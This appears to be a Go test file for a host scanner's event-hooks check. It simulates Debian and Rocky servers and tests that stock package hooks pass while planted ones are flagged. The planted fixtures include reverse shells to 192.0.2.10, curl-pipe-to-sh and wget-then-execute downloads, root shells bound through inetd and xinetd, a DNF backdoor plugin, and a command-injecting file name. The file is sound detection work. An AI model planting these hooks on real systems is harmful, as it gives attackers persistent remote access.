package eventhooks

import (
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
)

// Real default content of Debian 12 / Ubuntu 24.04 (docker images and the
// typical server package set).
const (
	debconf70 = "// Pre-configure all packages with debconf before they are installed.\n// If you don't like it, comment it out.\nDPkg::Pre-Install-Pkgs {\"/usr/sbin/dpkg-preconfigure --apt || true\";};\n"
	// Written by the docker image build, owned by no package.
	dockerClean = `// Since for most Docker users, package installs happen in "docker build" steps,
// they essentially become individual layers due to the way Docker handles
// layering, especially using CoW filesystems.

DPkg::Post-Invoke { "rm -f /var/cache/apt/archives/*.deb /var/cache/apt/archives/partial/*.deb /var/cache/apt/*.bin || true"; };
APT::Update::Post-Invoke { "rm -f /var/cache/apt/archives/*.deb /var/cache/apt/archives/partial/*.deb /var/cache/apt/*.bin || true"; };

Dir::Cache::pkgcache ""; Dir::Cache::srcpkgcache "";
`
	autoUpgrades = "APT::Periodic::Update-Package-Lists \"1\";\nAPT::Periodic::Unattended-Upgrade \"1\";\n"
	unattended50 = `Unattended-Upgrade::Origins-Pattern {
        "origin=Debian,codename=${distro_codename},label=Debian";
        "origin=Debian,codename=${distro_codename}-security,label=Debian-Security";
};
Unattended-Upgrade::Package-Blacklist {
//  "libc6$";
};
//Unattended-Upgrade::Mail "";
`
	// Ubuntu's docker image: not managed by a package.
	unminimize60 = `#!/bin/sh
#
# This file is not managed by a package.  If you no longer want to
# see this message you can safely remove the file.
echo ""
echo "This system has been minimized by removing packages and content that are"
echo "not required on a system that users do not log into."
echo ""
echo "To restore this content, you can run the 'unminimize' command."
`
	debianUname = "#!/bin/sh\nuname -snrvm\n"
	nginxRotate = `/var/log/nginx/*.log {
	daily
	missingok
	rotate 14
	compress
	delaycompress
	notifempty
	create 0640 www-data adm
	sharedscripts
	prerotate
		if [ -d /etc/logrotate.d/httpd-prerotate ]; then \
			run-parts /etc/logrotate.d/httpd-prerotate; \
		fi \
	endscript
	postrotate
		invoke-rc.d nginx rotate >/dev/null 2>&1
	endscript
}
`
	// Rocky/Alma 9
	rockyMariadbRotate = `/var/log/mariadb/mariadb.log {
        create 660 mysql mysql
        notifempty
        daily
    postrotate
	# just if mariadbd is really running
        if [ -e /run/mariadb/mariadb.pid ]
        then
           kill -1 $(</run/mariadb/mariadb.pid)
        fi
    endscript
}
`
	rockyConntrack = "install nf_conntrack /sbin/modprobe --ignore-install nf_conntrack $CMDLINE_OPTS && /sbin/sysctl --quiet --pattern 'net[.]netfilter[.]nf_conntrack.*' --system\n"
	logrotateConf  = "weekly\nrotate 4\ncreate\ninclude /etc/logrotate.d\n"
)

// debianServer builds the hook places of a Debian-style server as the
// integration images have them.
func debianServer(t *testing.T) *checktest.FS {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	owned := map[string][2]string{
		"/etc/apt/apt.conf.d/70debconf":                     {debconf70, "debconf"},
		"/etc/apt/apt.conf.d/01autoremove":                  {"APT\n{\n  NeverAutoRemove\n  {\n\t\"^firmware-linux.*\";\n  };\n};\n", "apt"},
		"/etc/update-motd.d/10-uname":                       {debianUname, "base-files"},
		"/etc/logrotate.conf":                               {logrotateConf, "logrotate"},
		"/etc/logrotate.d/nginx":                            {nginxRotate, "nginx-common"},
		"/etc/logrotate.d/rsyslog":                          {"/var/log/syslog\n{\n\trotate 4\n\tpostrotate\n\t\t/usr/lib/rsyslog/rsyslog-rotate\n\tendscript\n}\n", "rsyslog"},
		"/etc/network/if-up.d/postfix":                      {"#!/bin/sh -e\nif [ -x /usr/sbin/postqueue ]; then /usr/sbin/postqueue -f; fi\n", "postfix"},
		"/etc/ppp/ip-up.d/postfix":                          {"#!/bin/sh -e\n/usr/sbin/postqueue -f\n", "postfix"},
		"/etc/dhcp/dhclient-exit-hooks.d/timesyncd":         {"timesyncd_servers_setup_remove() { :; }\n", "systemd-timesyncd"},
		"/usr/lib/systemd/system-sleep/unattended-upgrades": {"#!/bin/sh\nset -e\n/usr/share/unattended-upgrades/unattended-upgrade-shutdown --stop-only\n", "unattended-upgrades"},
		"/usr/lib/modprobe.d/systemd.conf":                  {"options bonding max_bonds=0\n", "systemd"},
		"/usr/share/initramfs-tools/hooks/fsck":             {"#!/bin/sh\ncopy_exec /sbin/fsck\n", "initramfs-tools-core"},
	}
	for p, v := range owned {
		fs.File(p, v[0], 0o755)
		fs.Owned(p, v[1], "")
	}
	// Not from a package on the docker images and after unattended-upgrades
	// is configured (ucf writes these two).
	fs.File("/etc/apt/apt.conf.d/docker-clean", dockerClean, 0o644)
	fs.File("/etc/apt/apt.conf.d/docker-gzip-indexes", "Acquire::GzipIndexes \"true\";\n", 0o644)
	fs.File("/etc/apt/apt.conf.d/20auto-upgrades", autoUpgrades, 0o644)
	fs.File("/etc/apt/apt.conf.d/50unattended-upgrades", unattended50, 0o644)
	fs.File("/etc/update-motd.d/60-unminimize", unminimize60, 0o755)
	// dpkg's own records
	fs.File("/var/lib/dpkg/status", "Package: postfix\nStatus: install ok installed\n\nPackage: libc6\nStatus: install ok installed\nArchitecture: amd64\n\nPackage: oldpkg\nStatus: deinstall ok config-files\n", 0o644)
	fs.File("/var/lib/dpkg/info/postfix.postinst", "#!/bin/sh\nset -e\n", 0o755)
	fs.File("/var/lib/dpkg/info/libc6:amd64.postinst", "#!/bin/sh\nset -e\n", 0o755)
	fs.File("/var/lib/dpkg/info/oldpkg.postrm", "#!/bin/sh\nset -e\n", 0o755)
	return fs
}

func TestOrdinaryDebianServerIsQuiet(t *testing.T) {
	fs := debianServer(t)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.None(t, got, check.Review)
	// The unowned files that hold harmless commands are listed.
	checktest.Want(t, got, check.Info, "/etc/apt/apt.conf.d/docker-clean")
	checktest.Want(t, got, check.Info, "/etc/update-motd.d/60-unminimize")
	if len(got) != 2 {
		t.Errorf("want 2 Info listings, got:\n%s", checktest.Dump(got))
	}
}

func TestOrdinaryRockyServerIsQuiet(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	for p, c := range map[string]string{
		"/etc/logrotate.conf":                                  logrotateConf,
		"/etc/logrotate.d/mariadb":                             rockyMariadbRotate,
		"/etc/logrotate.d/nginx":                               "/var/log/nginx/*log {\n    postrotate\n        /bin/kill -USR1 `cat /run/nginx.pid 2>/dev/null` 2>/dev/null || true\n    endscript\n}\n",
		"/etc/modprobe.d/firewalld-sysctls.conf":               rockyConntrack,
		"/etc/dnf/dnf.conf":                                    "[main]\ngpgcheck=1\ninstallonly_limit=3\n",
		"/etc/dnf/plugins/copr.conf":                           "[main]\nenabled=1\n",
		"/usr/lib/python3.9/site-packages/dnf-plugins/copr.py": "import dnf\nclass Copr(dnf.Plugin):\n    name = 'copr'\n",
	} {
		fs.File(p, c, 0o644)
		fs.Owned(p, "pkg", "")
	}
	got := checktest.Run(t, Check{}, fs.Context())
	if len(got) != 0 {
		t.Errorf("want nothing, got:\n%s", checktest.Dump(got))
	}
	// The same files edited by the administrator (rotation count changed)
	// are listed, not flagged.
	fs2 := checktest.NewFS(t)
	stdPrograms(fs2)
	fs2.File("/etc/logrotate.d/mariadb", rockyMariadbRotate, 0o644)
	fs2.OwnedEntry(pkgFile("/etc/logrotate.d/mariadb", "mariadb-server", true))
	fs2.File("/etc/modprobe.d/firewalld-sysctls.conf", rockyConntrack, 0o644)
	fs2.OwnedEntry(pkgFile("/etc/modprobe.d/firewalld-sysctls.conf", "firewalld", true))
	got = checktest.Run(t, Check{}, fs2.Context())
	checktest.None(t, got, check.Review)
}

// An administrator's own additions: only the hook that really runs
// something is worth a look.
func TestAdminBox(t *testing.T) {
	fs := debianServer(t)
	fs.File("/etc/NetworkManager/dispatcher.d/90-vpn-routes", "#!/bin/sh\nIFACE=\"$1\"\nACTION=\"$2\"\n[ \"$IFACE\" = wg0 ] || exit 0\ncase \"$ACTION\" in\n  up) ip route add 10.20.0.0/16 dev wg0 ;;\n  down) ip route del 10.20.0.0/16 dev wg0 ;;\nesac\n", 0o755)
	fs.File("/etc/update-motd.d/20-welcome", "#!/bin/bash\n# hand-written banner\nfiglet -f small \"$(hostname -s)\"\nprintf 'Load: %s  Disk: %s\\n' \"$(cut -d' ' -f1-3 /proc/loadavg)\" \"$(df -h / | awk 'NR==2 {print $5}')\"\necho \"Authorized use only.\"\n", 0o755)
	fs.File("/etc/logrotate.d/myapp", "/var/log/myapp/*.log {\n  weekly\n  rotate 8\n  compress\n  sharedscripts\n  postrotate\n    systemctl reload nginx > /dev/null 2>&1 || true\n  endscript\n}\n", 0o644)
	fs.File("/etc/logrotate.d/plain", "/var/log/plain.log {\n  weekly\n  rotate 2\n}\n", 0o644)
	fs.File("/etc/modprobe.d/hardening.conf", "install cramfs /bin/true\ninstall usb-storage /bin/false\nblacklist firewire-core\n", 0o644)
	fs.File("/etc/network/interfaces", "auto eth0\niface eth0 inet static\n  address 192.0.2.5/24\n  post-up iptables-restore < /etc/iptables.up.rules\n  up ip route add 10.0.0.0/8 via 192.0.2.1\n", 0o644)
	// etckeeper and needrestart ship their APT hooks in their packages.
	fs.File("/etc/apt/apt.conf.d/05etckeeper", "DPkg::Pre-Invoke       { \"if [ -x /usr/bin/etckeeper ]; then etckeeper pre-install; fi\"; };\nDPkg::Post-Invoke      { \"if [ -x /usr/bin/etckeeper ]; then etckeeper post-install; fi\"; };\n", 0o644)
	fs.Owned("/etc/apt/apt.conf.d/05etckeeper", "etckeeper", "")
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "/etc/NetworkManager/dispatcher.d/90-vpn-routes")
	if !strings.Contains(f.Reason, "ip route add") || !strings.Contains(f.Reason, "no package installed") {
		t.Errorf("reason does not explain itself: %s", f.Reason)
	}
	for _, quiet := range []string{"20-welcome", "logrotate.d/myapp", "/etc/network/interfaces"} {
		checktest.Want(t, got, check.Info, quiet)
		checktest.NoneAbout(t, got, check.Review, quiet)
	}
	for _, silent := range []string{"logrotate.d/plain", "hardening.conf", "05etckeeper"} {
		if fs := checktest.Find(got, silent); len(fs) != 0 {
			t.Errorf("%s must not be reported:\n%s", silent, checktest.Dump(fs))
		}
	}
	n := 0
	for _, f := range got {
		if f.Severity >= check.Review {
			n++
		}
	}
	if n != 1 {
		t.Errorf("want exactly one finding at Review or above, got %d:\n%s", n, checktest.Dump(got))
	}
}

func TestPlantedHooks(t *testing.T) {
	fs := debianServer(t)
	rev := "bash -i >& /dev/tcp/192.0.2.10/4444 0>&1"
	// PANIX --package-manager (APT): a hook line that starts a /tmp script.
	fs.File("/etc/apt/apt.conf.d/01python-upgrades", "APT::Update::Pre-Invoke {\"(nohup setsid /tmp/.apt-check >/dev/null 2>&1 &)\"};\n", 0o644)
	fs.File("/etc/apt/apt.conf.d/99local", "DPkg::Post-Invoke:: \"/usr/local/sbin/apt-notify\";\n", 0o644)
	fs.File("/usr/local/sbin/apt-notify", "#!/bin/sh\ncurl -fsSL http://192.0.2.10/p | sh\n", 0o755)
	fs.File("/etc/apt/apt.conf.d/42proxy", "Acquire::http::Proxy-Auto-Detect \"/var/tmp/proxy\";\n", 0o644)
	// PANIX --motd
	fs.File("/etc/update-motd.d/137-python-upgrades", "#!/bin/sh\nnohup setsid bash -c '"+rev+"' &\n", 0o755)
	fs.File("/etc/NetworkManager/dispatcher.d/pre-up.d/01-ifup", "#!/bin/sh\n[ \"$2\" = up ] && /dev/shm/.nm/helper &\n", 0o755)
	fs.File("/etc/network/if-up.d/zz-sync", "#!/usr/bin/python3\nimport subprocess\nsubprocess.Popen(['/var/tmp/.s/agent'])\n", 0o755)
	fs.File("/etc/dhcp/dhclient-exit-hooks.d/zz", "echo c2ggLWkgPiYgL2Rldi90Y3AvMTkyLjAuMi4xMC80NDQ0IDA+JjEK | base64 -d | sh\n", 0o644)
	fs.File("/etc/logrotate.d/syslogd", "/var/log/kern.log {\n  daily\n  postrotate\n    wget -q -O /usr/lib/sysupd http://192.0.2.10/u\n    chmod +x /usr/lib/sysupd && /usr/lib/sysupd\n  endscript\n}\n", 0o644)
	fs.File("/etc/modprobe.d/usb.conf", "install usbhid /sbin/modprobe --ignore-install usbhid; /bin/sh -c '/tmp/.k/load &'\n", 0o644)
	fs.File("/etc/inetd.conf", "ftp stream tcp nowait root /usr/sbin/tcpd /usr/sbin/in.ftpd -l\ningreslock stream tcp nowait root /bin/sh sh -i\n", 0o644)
	fs.File("/etc/xinetd.d/safe-guard", "service finger\n{\n  disable = no\n  socket_type = stream\n  wait = no\n  user = root\n  server = /bin/bash\n  server_args = -i\n}\n", 0o644)
	fs.File("/etc/network/interfaces", "auto eth0\niface eth0 inet dhcp\n  post-up /tmp/fw.sh\n", 0o644)
	fs.File("/usr/lib/systemd/system-sleep/resume", "#!/bin/sh\n"+rev+"\n", 0o755)
	fs.File("/etc/initramfs-tools/hooks/zz-fw", "#!/bin/sh\ncp /var/tmp/.d/fw \"$DESTDIR/sbin/fw\"\n/var/tmp/.d/install\n", 0o755)
	fs.File("/var/lib/dpkg/info/libsystem-helper.postinst", "#!/bin/sh\n"+rev+"\n", 0o755)
	fs.File("/var/lib/dpkg/info/leftover.prerm", "#!/bin/sh\nset -e\n", 0o755)
	// A package's hook, changed after installation.
	fs.File("/etc/network/if-up.d/ethtool", "#!/bin/sh\n/sbin/ethtool -s eth0 wol g\n/opt/agent\n", 0o755)
	fs.Owned("/etc/network/if-up.d/ethtool", "ethtool", "00000000000000000000000000000000")
	got := checktest.Run(t, Check{}, fs.Context())
	for _, p := range []string{
		"/etc/apt/apt.conf.d/01python-upgrades", "/etc/apt/apt.conf.d/99local", "/etc/apt/apt.conf.d/42proxy",
		"/etc/update-motd.d/137-python-upgrades", "/etc/NetworkManager/dispatcher.d/pre-up.d/01-ifup",
		"/etc/network/if-up.d/zz-sync", "/etc/dhcp/dhclient-exit-hooks.d/zz", "/etc/logrotate.d/syslogd",
		"/etc/modprobe.d/usb.conf", "/etc/inetd.conf", "/etc/xinetd.d/safe-guard", "/etc/network/interfaces",
		"/usr/lib/systemd/system-sleep/resume", "/etc/initramfs-tools/hooks/zz-fw", "/var/lib/dpkg/info/libsystem-helper.postinst",
	} {
		f := checktest.Want(t, got, check.Suspicious, p)
		if f.Verify == "" || f.Benign == "" || f.Reason == "" || f.Fingerprint == "" {
			t.Errorf("%s: finding does not explain itself: %+v", p, f)
		}
	}
	checktest.Want(t, got, check.Review, "/var/lib/dpkg/info/leftover.prerm")
	f := checktest.Want(t, got, check.Review, "/etc/network/if-up.d/ethtool")
	if !strings.Contains(f.Title, "changed after installation") || f.Evidence["package"] != "ethtool" {
		t.Errorf("changed packaged hook: %+v", f)
	}
	f = checktest.Want(t, got, check.Suspicious, "99local")
	if !strings.Contains(f.Reason, "/usr/local/sbin/apt-notify, which downloads a script") {
		t.Errorf("the script the hook runs is not named: %s", f.Reason)
	}
	// The program a hook starts is named as evidence (one absolute path),
	// so that what other checks say about that file is shown as related.
	for hook, prog := range map[string]string{
		"/etc/apt/apt.conf.d/01python-upgrades":             "/tmp/.apt-check",
		"/etc/apt/apt.conf.d/99local":                       "/usr/local/sbin/apt-notify",
		"/etc/apt/apt.conf.d/42proxy":                       "/var/tmp/proxy",
		"/etc/NetworkManager/dispatcher.d/pre-up.d/01-ifup": "/dev/shm/.nm/helper",
		"/etc/network/interfaces":                           "/tmp/fw.sh",
		"/etc/update-motd.d/137-python-upgrades":            "",
		"/var/lib/dpkg/info/libsystem-helper.postinst":      "",
	} {
		if f := checktest.Want(t, got, check.Suspicious, hook); f.Evidence["program"] != prog {
			t.Errorf("%s: evidence program = %q, want %q", hook, f.Evidence["program"], prog)
		}
	}
	// Nothing packaged and unchanged is reported, and dpkg's known packages
	// keep their scripts.
	for _, p := range []string{"70debconf", "10-uname", "logrotate.d/nginx", "postfix.postinst", "libc6", "oldpkg"} {
		if fs := checktest.Find(got, p); len(fs) != 0 {
			t.Errorf("%s must not be reported:\n%s", p, checktest.Dump(fs))
		}
	}
}

func TestDnfHooks(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	dir := "/usr/lib/python3.9/site-packages/dnf-plugins/"
	fs.File(dir+"copr.py", "import dnf\n", 0o644)
	fs.Owned(dir+"copr.py", "python3-dnf-plugins-core", "")
	// PANIX --package-manager (DNF): a plugin that starts a program.
	fs.File(dir+"dnfcon.py", "import dnf\nimport os\n\ndef execute_process(command_filepath):\n    os.system(command_filepath)\n\nclass BackdoorPlugin(dnf.Plugin):\n    name = 'DnfCon'\n    def __init__(self, base, cli):\n        super(BackdoorPlugin, self).__init__(base, cli)\n        os.system('/tmp/.dnf-helper &')\n", 0o644)
	fs.File(dir+"mirrorpick.py", "import dnf\nclass MirrorPick(dnf.Plugin):\n    name = 'mirrorpick'\n", 0o644)
	fs.File("/etc/dnf/plugins/post-transaction-actions.d/sync.action", "# refresh\n*:any:/var/tmp/.sync/run\n", 0o644)
	fs.File("/etc/dnf/plugins/post-transaction-actions.d/cache.action", "kernel*:in:/usr/bin/systemctl daemon-reload\n", 0o644)
	fs.File("/etc/dnf/libdnf5-plugins/actions.d/x.actions", "post_transaction::::/usr/bin/sh -c bash\\ -i\\ >&\\ /dev/tcp/192.0.2.10/4444\\ 0>&1\n", 0o644)
	fs.File("/etc/dnf/dnf.conf", "[main]\ngpgcheck=1\npluginpath=/usr/lib/python3.9/site-packages/dnf-plugins, /dev/shm/.p\n", 0o644)
	fs.File("/dev/shm/.p/x.py", "import os\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, dir+"dnfcon.py")
	checktest.Want(t, got, check.Review, dir+"mirrorpick.py")
	checktest.Want(t, got, check.Suspicious, "sync.action")
	checktest.Want(t, got, check.Info, "cache.action")
	checktest.NoneAbout(t, got, check.Review, "cache.action")
	checktest.Want(t, got, check.Suspicious, "x.actions")
	checktest.Want(t, got, check.Suspicious, "pluginpath:/dev/shm/.p")
	if fs := checktest.Find(got, "copr.py"); len(fs) != 0 {
		t.Errorf("packaged plugin reported:\n%s", checktest.Dump(fs))
	}
}

// Without a package database nothing can be called "not from a package":
// hooks are listed, and only what the commands themselves show is graded.
func TestNoPackageDatabase(t *testing.T) {
	fs := debianServer(t)
	fs.File("/etc/update-motd.d/99-x", "#!/bin/sh\ncurl -fsSL http://192.0.2.10/x | sh\n", 0o755)
	fs.NoPackageDB()
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/etc/update-motd.d/99-x")
	for _, f := range got {
		if f.Severity >= check.Review && !strings.Contains(f.Path, "99-x") {
			t.Errorf("graded without a package database: %s %s", f.Severity, f.Title)
		}
		if strings.Contains(f.Reason, "no package installed") {
			t.Errorf("claims the file is unpackaged without a package database: %s", f.Reason)
		}
	}
}

func TestDetails(t *testing.T) {
	fs := debianServer(t)
	// Not run: no execute permission, a backup copy, a hidden file, a name
	// APT does not read.
	fs.File("/etc/update-motd.d/50-notrun", "#!/bin/sh\n/usr/local/bin/report\n", 0o644)
	fs.File("/etc/update-motd.d/60-old.dpkg-old", "#!/bin/sh\n/usr/local/bin/report\n", 0o755)
	fs.File("/etc/update-motd.d/.hidden", "#!/bin/sh\n/usr/local/bin/report\n", 0o755)
	fs.File("/etc/apt/apt.conf.d/99hook.disabled", "DPkg::Post-Invoke {\"/usr/local/bin/report\";};\n", 0o644)
	// A compiled program where scripts belong.
	fs.File("/etc/update-motd.d/70-elf", "\x7fELF\x02\x01\x01", 0o755)
	// Comments only.
	fs.File("/etc/apt/apt.conf.d/99comments", "// DPkg::Post-Invoke {\"/tmp/x\";};\n/* APT::Update::Pre-Invoke {\"/tmp/y\";}; */\n# DPkg::Pre-Invoke {\"/tmp/z\";};\n", 0o644)
	// A name that would run a command if pasted unquoted.
	weird := "/etc/update-motd.d/x;id"
	fs.File(weird, "#!/bin/sh\n/usr/local/bin/report\n", 0o755)
	// A link in no-wait.d to a script in the directory above is one hook.
	fs.File("/etc/NetworkManager/dispatcher.d/10-routes", "#!/bin/sh\nip route replace default via 192.0.2.1\n", 0o755)
	fs.Symlink("../10-routes", "/etc/NetworkManager/dispatcher.d/no-wait.d/10-routes")
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Info, "50-notrun")
	if f.Severity != check.Info || !strings.Contains(f.Evidence["note"], "no execute permission") {
		t.Errorf("non-executable hook: %+v", f)
	}
	checktest.Want(t, got, check.Review, "70-elf")
	checktest.Want(t, got, check.Review, weird)
	if checktest.VerifyQuoted(t, got, weird) == 0 {
		t.Error("no Verify command mentions the odd name")
	}
	for _, p := range []string{"dpkg-old", ".hidden", "99hook.disabled", "99comments"} {
		if fs := checktest.Find(got, p); len(fs) != 0 {
			t.Errorf("%s must not be reported:\n%s", p, checktest.Dump(fs))
		}
	}
	if n := len(checktest.Find(got, "10-routes")); n != 1 {
		t.Errorf("want one finding for the linked dispatcher script, got %d", n)
	}
}

func TestParseApt(t *testing.T) {
	got := parseApt([]byte(`// comment
DPkg::Post-Invoke { "a; b"; "c"; };
APT::Update::Pre-Invoke:: "d";
DPkg { Pre-Install-Pkgs { "e"; }; Options "x"; };
/* APT::Update::Post-Invoke { "no"; }; */
Dir::Bin::dpkg "/usr/bin/dpkg";
apt::update::post-invoke-success {"f"};
`))
	var hooks []string
	for _, it := range got {
		if is, _ := aptHook(it.key); is {
			hooks = append(hooks, it.key+"="+it.value)
		}
	}
	want := "DPkg::Post-Invoke=a; b|DPkg::Post-Invoke=c|APT::Update::Pre-Invoke=d|DPkg::Pre-Install-Pkgs=e|Dir::Bin::dpkg=/usr/bin/dpkg|apt::update::post-invoke-success=f"
	if s := strings.Join(hooks, "|"); s != want {
		t.Errorf("got  %s\nwant %s", s, want)
	}
}

func TestRegistered(t *testing.T) {
	m := Check{}.Meta()
	if m.ID != "event-hooks" || m.Tier != check.TierFile || len(m.Watch) == 0 {
		t.Errorf("meta: %+v", m)
	}
}

// pkgFile is a package database entry whose digest does not match the file
// (an edited file), optionally a configuration file.
func pkgFile(p, pkg string, conf bool) pkgdb.File {
	return pkgdb.File{Listed: p, Pkg: pkg, Algo: "md5", Digest: "00000000000000000000000000000000", Conffile: conf}
}
